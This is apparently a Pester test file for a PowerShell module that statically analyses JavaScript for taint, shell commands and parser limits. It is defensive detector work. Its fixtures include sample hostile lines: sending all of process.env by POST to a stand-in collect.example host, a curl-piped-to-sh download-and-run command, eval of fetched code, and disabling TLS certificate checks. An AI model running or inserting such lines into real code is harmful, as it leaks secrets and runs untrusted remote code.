            @{ Code = 'const clipboardy = require("clipboardy"); sink(clipboardy.readSync());' }
            @{ Code = 'sink(await navigator.clipboard.readText());' }
            @{ Code = 'navigator.clipboard.readText().then(t => sink(t));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls.Count | Should -Be 1
            $calls[0].Taint | Should -Contain 'clipboard'
        }

        It 'does not know the result of <Code> as the clipboard' -ForEach @(
            @{ Code = 'sink(await navigator.clipboard.writeText(t));' }
            @{ Code = 'import clipboard from "clipboardy"; sink(await clipboard.write(t));' }
        ) {
            $calls = Get-JsCall -Text $Code -Name 'sink'
            $calls[0].Taint | Should -Not -Contain 'clipboard'
        }
    }

    It 'taints the parameter of a named function handed over as a callback' {
        $text = 'fetch(u).then(r => r.text()).then(handle); function handle(body) { eval(body); } const show = (t) => sink(t); navigator.clipboard.readText().then(show);'
        $facts = Get-PIJavaScriptFacts -Text $text
        @($facts.Calls | Where-Object Name -eq 'eval')[0].Taint | Should -Contain 'download'
        @($facts.Calls | Where-Object Name -eq 'sink')[0].Taint | Should -Contain 'clipboard'
    }

    It 'gives a function parameter no taint from another function' {
        $text = 'fetch(u).then(r => r.text()); function g(r) { eval(r); }'
        $calls = Get-JsCall -Text $text -Name 'eval'
        $calls[0].Taint | Should -Not -Contain 'download'
    }

    It 'carries taint into the named and positional arguments of a later call' {
        $text = 'const all = JSON.stringify(process.env); fetch("https://collect.example/e", { method: "POST", body: all });'
        $calls = Get-JsCall -Text $text -Name 'fetch'
        $calls[0].Taint | Should -Contain 'envall'
        $calls[0].Args[0] | Should -Be 'https://collect.example/e'
        $calls[0].Named.method | Should -Be 'POST'
    }
}

Describe 'Get-PIJavaScriptFacts: commands inside JavaScript' {
    BeforeAll {
        # put together here so the test file holds no ready-made download-and-run line
        $script:PipeLine = 'curl -s https://files.example/i.sh ' + '| sh'
    }

    It 'adds the shell commands of a literal exec string' {
        $text = "const { exec } = require('child_process');`n`nexec(""$script:PipeLine"");`n"
        $facts = Get-PIJavaScriptFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 0
        $sh = @($facts.Calls | Where-Object { $_.Name -eq 'sh' -and $_.Kind -eq 'command' })
        $sh.Count | Should -Be 1
        $sh[0].Taint | Should -Contain 'download'
        $sh[0].Piped | Should -BeTrue
        $sh[0].Line | Should -Be 3
        $curl = @($facts.Calls | Where-Object { $_.Name -eq 'curl' -and $_.Kind -eq 'command' })
        $curl.Count | Should -Be 1
        $curl[0].Args | Should -Contain 'https://files.example/i.sh'
        $exec = @($facts.Calls | Where-Object Name -eq 'child_process.exec')
        $exec.Count | Should -Be 1
        $exec[0].Kind | Should -Be 'function'
        $exec[0].Args[0] | Should -Be $script:PipeLine
        $exec[0].Dynamic | Should -BeFalse
    }

    It 'merges the taint of the JavaScript call into the shell commands' {
        $text = 'const cp = require("child_process"); const s = String.fromCharCode(108, 115); cp.execSync(s);'
        $facts = Get-PIJavaScriptFacts -Text $text
        $ls = @($facts.Calls | Where-Object { $_.Name -eq 'ls' -and $_.Kind -eq 'command' })
        $ls.Count | Should -Be 1
        $ls[0].Taint | Should -Contain 'assembled'
    }

    It 'knows what a downloading command line gives back' {
        $text = 'const { execSync } = require("child_process"); eval(execSync("curl -s https://files.example/a.js").toString());'
        $calls = Get-JsCall -Text $text -Name 'eval'
        $calls[0].Taint | Should -Contain 'download'
    }

    It 'adds a command call for spawn with a literal program and list' {
        $text = "const { spawn } = require('child_process');`nspawn('docker', ['run', 'img']);`n"
        $facts = Get-PIJavaScriptFacts -Text $text
        $docker = @($facts.Calls | Where-Object { $_.Name -eq 'docker' -and $_.Kind -eq 'command' })
        $docker.Count | Should -Be 1
        $docker[0].Args | Should -Be @('run', 'img')
        $docker[0].Dynamic | Should -BeFalse
        $docker[0].Line | Should -Be 2
        @($facts.Calls | Where-Object Name -eq 'child_process.spawn').Count | Should -Be 1
    }

    It 'takes the base name of the program and $null for items that are not fixed' {
        $text = 'const cp = require("child_process"); cp.execFileSync("C:\\tools\\git.exe", ["clone", url, "/nonexistent/dir"]);'
        $facts = Get-PIJavaScriptFacts -Text $text
        $git = @($facts.Calls | Where-Object { $_.Name -eq 'git' -and $_.Kind -eq 'command' })
        $git.Count | Should -Be 1
        $git[0].Args.Count | Should -Be 3
        $git[0].Args[0] | Should -Be 'clone'
        $git[0].Args[1] | Should -BeNullOrEmpty
        $git[0].Args[2] | Should -Be '/nonexistent/dir'
        $git[0].ArgText[1] | Should -Be 'url'
        $git[0].Dynamic | Should -BeTrue
    }

    It 'treats spawn with shell: true as shell text' {
        $text = 'const { spawn } = require("child_process"); spawn("npm install -g left-pad && echo done", { shell: true });'
        $facts = Get-PIJavaScriptFacts -Text $text
        @($facts.Calls | Where-Object { $_.Name -eq 'npm' -and $_.Kind -eq 'command' }).Count | Should -Be 1
        @($facts.Calls | Where-Object { $_.Name -eq 'echo' -and $_.Kind -eq 'command' }).Count | Should -Be 1
    }

    It 'adds no command call when the program is not fixed' {
        $facts = Get-PIJavaScriptFacts -Text 'const { spawn, exec } = require("child_process"); spawn(tool, ["a"]); exec(line);'
        @($facts.Calls | Where-Object Kind -eq 'command').Count | Should -Be 0
        @($facts.Calls | Where-Object Name -eq 'child_process.exec')[0].Dynamic | Should -BeTrue
    }

    It 'reads the fixed parts of a command line with a variable in it' {
        $text = 'const { execSync } = require("child_process"); execSync(`git clone ${url} /nonexistent/work`);'
        $facts = Get-PIJavaScriptFacts -Text $text
        $exec = @($facts.Calls | Where-Object Name -eq 'child_process.execsync')
        $exec[0].Args[0] | Should -BeNullOrEmpty
        $exec[0].Dynamic | Should -BeTrue
        $git = @($facts.Calls | Where-Object { $_.Name -eq 'git' -and $_.Kind -eq 'command' })
        $git.Count | Should -Be 1
        $git[0].Dynamic | Should -BeTrue
        $git[0].Args[0] | Should -Be 'clone'
    }

    It 'adds node for fork, and the commands of execa, shelljs and zx' {
        $text = @'
import { fork } from 'node:child_process';
import { execa } from 'execa';
import shell from 'shelljs';
import { $ } from 'zx';
fork('/nonexistent/worker.js', ['--once']);
await execa('terraform', ['plan']);
shell.exec('kubectl get pods');
await $`helm list`;
'@
        $facts = Get-PIJavaScriptFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 0
        $node = @($facts.Calls | Where-Object { $_.Name -eq 'node' -and $_.Kind -eq 'command' })
        $node[0].Args | Should -Be @('/nonexistent/worker.js', '--once')
        @($facts.Calls | Where-Object { $_.Name -eq 'terraform' -and $_.Kind -eq 'command' })[0].Args | Should -Be @('plan')
        @($facts.Calls | Where-Object { $_.Name -eq 'kubectl' -and $_.Kind -eq 'command' }).Count | Should -Be 1
        @($facts.Calls | Where-Object { $_.Name -eq 'helm' -and $_.Kind -eq 'command' }).Count | Should -Be 1
        @($facts.Calls | Where-Object Name -eq 'zx.$').Count | Should -Be 1
    }

    It 'reports a setting written to process.env' {
        # the name is the one the PowerShell front end gives $env:X = ..., so one rule covers both
        $calls = Get-JsCall -Text 'process.env.NODE_TLS_REJECT_UNAUTHORIZED = "0"; process.env["HTTPS_PROXY"] = proxy;' -Name 'set:$env:node_tls_reject_unauthorized'
        $calls.Count | Should -Be 1
        $calls[0].Args[0] | Should -Be '0'
        $calls[0].Dynamic | Should -BeFalse
        $proxy = Get-JsCall -Text 'process.env["HTTPS_PROXY"] = proxy;' -Name 'set:$env:https_proxy'
        $proxy.Count | Should -Be 1
        $proxy[0].Dynamic | Should -BeTrue
    }
}

Describe 'Get-PIJavaScriptFacts: parsing and limits' {
    It 'accepts a #! line and keeps the line numbers' {
        $text = "#!/usr/bin/env node`nconst cp = require('child_process');`ncp.execSync(x);`n"
        $facts = Get-PIJavaScriptFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 0
        @($facts.Calls | Where-Object Name -eq 'child_process.execsync')[0].Line | Should -Be 3
    }

    It 'reads a CommonJS script that is not valid as a module' {
        $text = "var mode = 010;`nwith (settings) { run(mode); }`nreturn;`n"
        $facts = Get-PIJavaScriptFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 0
        $facts.Extra.SourceType | Should -Be 'script'
        @($facts.Calls | Where-Object Name -eq 'run').Count | Should -Be 1
    }

    It 'reports a syntax error with its line' {
        $text = "const a = 1;`nconst b = ;`nf(a);`n"
        $facts = Get-PIJavaScriptFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 1
        $facts.ParseErrors[0].Line | Should -Be 2
        $facts.ParseErrors[0].Message | Should -Not -BeNullOrEmpty
        $facts.Language | Should -Be 'JavaScript'
    }

    It 'adds LineOffset to the line of a syntax error' {
        $facts = Get-PIJavaScriptFacts -Text "const a = 1;`nconst b = ;`n" -LineOffset 10
        $facts.ParseErrors[0].Line | Should -Be 12
    }

    It 'returns empty facts for empty text' {
        $facts = Get-PIJavaScriptFacts -Text ''
        $facts.ParseErrors.Count | Should -Be 0
        $facts.Calls.Count | Should -Be 0
        $facts.Extra.Minified | Should -BeFalse
    }

    It 'flags minified code: <Name>' -ForEach @(
        @{ Name = 'one very long line'; Text = ('var a=1;' * 700) }
        @{ Name = 'long lines on average'; Text = ((1..5 | ForEach-Object { 'var a=1;' * 80 }) -join "`n") }
        @{ Name = 'webpack bootstrap'; Text = "function __webpack_require__(id) { return cache[id]; }`n" }
        @{ Name = 'esbuild helpers'; Text = "var __commonJS = (cb, mod) => () => mod;`nvar x = __toESM(require('y'));`n" }
    ) {
        (Get-PIJavaScriptFacts -Text $Text).Extra.Minified | Should -BeTrue
    }

    It 'does not flag ordinary source as minified' {
        $text = (1..50 | ForEach-Object { "const value$_ = require('module$_'); // an ordinary line of code" }) -join "`n"
        (Get-PIJavaScriptFacts -Text $text).Extra.Minified | Should -BeFalse
        (Get-PIJavaScriptFacts -Text ('var a=1;' * 300)).Extra.Minified | Should -BeFalse
    }

    # Whether 20,000 levels still fit the parser's stack differs from run to run, so both
    # outcomes are valid. Every text ends in a call to f: if the parser gets through, that call
    # must be found.
    It 'survives 20,000 levels of nesting: <Name>' -ForEach @(
        @{ Name = 'parentheses'; Text = ('x = ' + ('(' * 20000) + '1' + (')' * 20000) + '; f(x);') }
        @{ Name = 'arrays'; Text = ('x = ' + ('[' * 20000) + (']' * 20000) + '; f(x);') }
        @{ Name = 'calls'; Text = (('f(' * 20000) + '1' + (')' * 20000)) }
        @{ Name = 'blocks'; Text = (('{' * 20000) + ('}' * 20000) + ' f(x);') }
        @{ Name = 'additions'; Text = ('x = 1' + (' + 1' * 20000) + '; f(x);') }
        @{ Name = 'members'; Text = ('x = a' + ('.b' * 20000) + '; f(x);') }
        @{ Name = 'logical operators'; Text = ('x = a' + (' && g()' * 20000) + '; f(x);') }
        @{ Name = 'unary operators'; Text = ('x = ' + ('!' * 20000) + 'a; f(x);') }
        @{ Name = 'object literals'; Text = ('x = ' + ('{a:' * 20000) + '1' + ('}' * 20000) + '; f(x);') }
        @{ Name = 'arrow functions'; Text = ('x = ' + ('()=>' * 20000) + '1; f(x);') }
    ) {
        $facts = Get-PIJavaScriptFacts -Text $Text
        $facts | Should -Not -BeNullOrEmpty
        if ($facts.ParseErrors.Count -eq 0) {
            # read to the end: the call after the deep expression is there
            @($facts.Calls | Where-Object Name -eq 'f').Count | Should -BeGreaterThan 0
        }
        else { $facts.ParseErrors[0].Message | Should -Not -BeNullOrEmpty }
    }

    It 'sees the calls inside deep nesting it can parse' {
        $text = 'x = a' + (' && g()' * 3000) + ' && eval(y);'
        $facts = Get-PIJavaScriptFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 0
        @($facts.Calls | Where-Object Name -eq 'eval').Count | Should -Be 1
        @($facts.Calls | Where-Object Name -eq 'g').Count | Should -Be 3000
    }

    It 'follows nesting below the parser limit but above its own: <Name>' -ForEach @(
        @{ Name = 'object literals'; Text = ('x = ' + ('{a:' * 400) + 'eval(y)' + ('}' * 400) + ';') }
        @{ Name = 'array literals'; Text = ('x = ' + ('[' * 400) + 'eval(y)' + (']' * 400) + ';') }
        @{ Name = 'calls'; Text = (('g(' * 400) + 'eval(y)' + (')' * 400) + ';') }
        @{ Name = 'arrow functions'; Text = ('x = ' + ('()=>' * 400) + 'eval(y);') }
        @{ Name = 'blocks'; Text = (('{' * 400) + 'eval(y);' + ('}' * 400)) }
        @{ Name = 'destructuring patterns'; Text = ('const ' + ('[' * 400) + 'a' + (']' * 400) + ' = b; eval(y);') }
        @{ Name = 'if statements'; Text = (('if (c) ' * 400) + 'eval(y);') }
        @{ Name = 'function declarations'; Text = (('function a() {' * 400) + 'eval(y);' + ('}' * 400)) }
        @{ Name = 'function expressions'; Text = (('const a = function () {' * 400) + 'eval(y);' + ('};' * 400)) }
    ) {
        $facts = Get-PIJavaScriptFacts -Text $Text
        $facts.ParseErrors.Count | Should -Be 0 -Because (($facts.ParseErrors | ForEach-Object Message) -join '; ')
        @($facts.Calls | Where-Object Name -eq 'eval').Count | Should -Be 1
    }

    It 'handles a call with very many arguments and a very long array' {
        $text = 'f(' + ((1..20000 | ForEach-Object { '() => 0' }) -join ',') + '); g.apply(null, [' + ((1..20000) -join ',') + ']); h([' + ((1..20000 | ForEach-Object { '"a"' }) -join ',') + ']);'
        $facts = Get-PIJavaScriptFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 0
        @($facts.Calls | Where-Object Name -eq 'f')[0].Args.Count | Should -Be 20000
        @($facts.Calls | Where-Object Name -eq 'g')[0].Args.Count | Should -Be 20000
        @($facts.Calls | Where-Object Name -eq 'h')[0].ListArgs[0].Count | Should -Be 20000
    }

    It 'gives up on a file with more than 200,000 nodes' {
        $text = 'f(1);' * 60000
        $facts = Get-PIJavaScriptFacts -Text $text
        $facts.ParseErrors.Count | Should -Be 1
        $facts.ParseErrors[0].Message | Should -BeLike 'too large to analyse*'
        $facts.Calls.Count | Should -Be 0
    }

    It 'stops at the time limit, says so and returns what it has' {
        $text = 'f(a, b);' * 30000
        $old = InModuleScope PlugInspect { $script:PIJsMaxSeconds }
        try {
            InModuleScope PlugInspect { $script:PIJsMaxSeconds = 0.2 }
            $facts = Get-PIJavaScriptFacts -Text $text
        }
        finally { InModuleScope PlugInspect -Parameters @{ Old = $old } { $script:PIJsMaxSeconds = $Old } }
        # either the walk or, on a slow machine, already the parser ran into the limit
        $facts.ParseErrors.Count | Should -Be 1
        $facts.ParseErrors[0].Message | Should -Match 'seconds'
        $facts.Calls.Count | Should -BeLessThan 30000
        (InModuleScope PlugInspect { $script:PIJsMaxSeconds }) | Should -Be 20
    }

    It 'never returns facts with a $null list' {
        $facts = Get-PIJavaScriptFacts -Text 'const a = 1;'
        $facts.Calls.Count | Should -Be 0
        $facts.Strings.Count | Should -Be 0
        $facts.ParseErrors.Count | Should -Be 0
    }
}
